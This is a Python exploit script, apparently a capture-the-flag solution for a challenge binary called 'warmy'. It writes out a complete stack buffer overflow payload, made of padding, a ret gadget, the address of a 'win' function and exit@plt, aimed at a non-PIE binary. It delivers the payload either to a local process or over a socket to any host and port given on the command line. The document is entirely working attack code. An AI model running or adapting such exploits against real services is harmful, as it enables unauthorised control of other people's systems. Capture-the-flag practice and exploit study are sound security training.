#!/usr/bin/env python3
import os
import socket
import struct
import subprocess
import sys
import time
from pathlib import Path

ROOT = Path(__file__).resolve().parent
BIN = ROOT / "warmy"

# Static addresses because the binary is non-PIE.
OFFSET = 0x40 + 8
RET = 0x40101a
WIN = 0x401236
EXIT_PLT = 0x401140

p64 = lambda x: struct.pack("<Q", x)
payload = b"A" * OFFSET + p64(RET) + p64(WIN) + p64(EXIT_PLT) + b"\n"

def exploit_remote(host: str, port: int) -> None:
    s = socket.create_connection((host, port), timeout=5)
    s.settimeout(1.0)
    data = b""
    # Read initial banner if present.
    try:
        while b"Hola!" not in data and len(data) < 4096:
            chunk = s.recv(4096)
            if not chunk:
                break
            data += chunk
    except socket.timeout:
        pass
    if data:
        sys.stdout.buffer.write(data)
        sys.stdout.buffer.flush()

    s.sendall(payload)

    while True:
        try:
            chunk = s.recv(4096)
        except socket.timeout:
            break
        if not chunk:
            break
        sys.stdout.buffer.write(chunk)
        sys.stdout.buffer.flush()
    s.close()

def exploit_local() -> None:
    # The ELF interpreter is './ld-linux-x86-64.so.2', so cwd must contain it.
    p = subprocess.Popen(
        [str(BIN)],
        cwd=str(ROOT),
        stdin=subprocess.PIPE,
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE,
    )
    out, err = p.communicate(payload, timeout=3)
    sys.stdout.buffer.write(out)
    if err:
        sys.stderr.buffer.write(err)

if __name__ == "__main__":
    if len(sys.argv) >= 3:
        exploit_remote(sys.argv[1], int(sys.argv[2]))
    else:
        exploit_local()
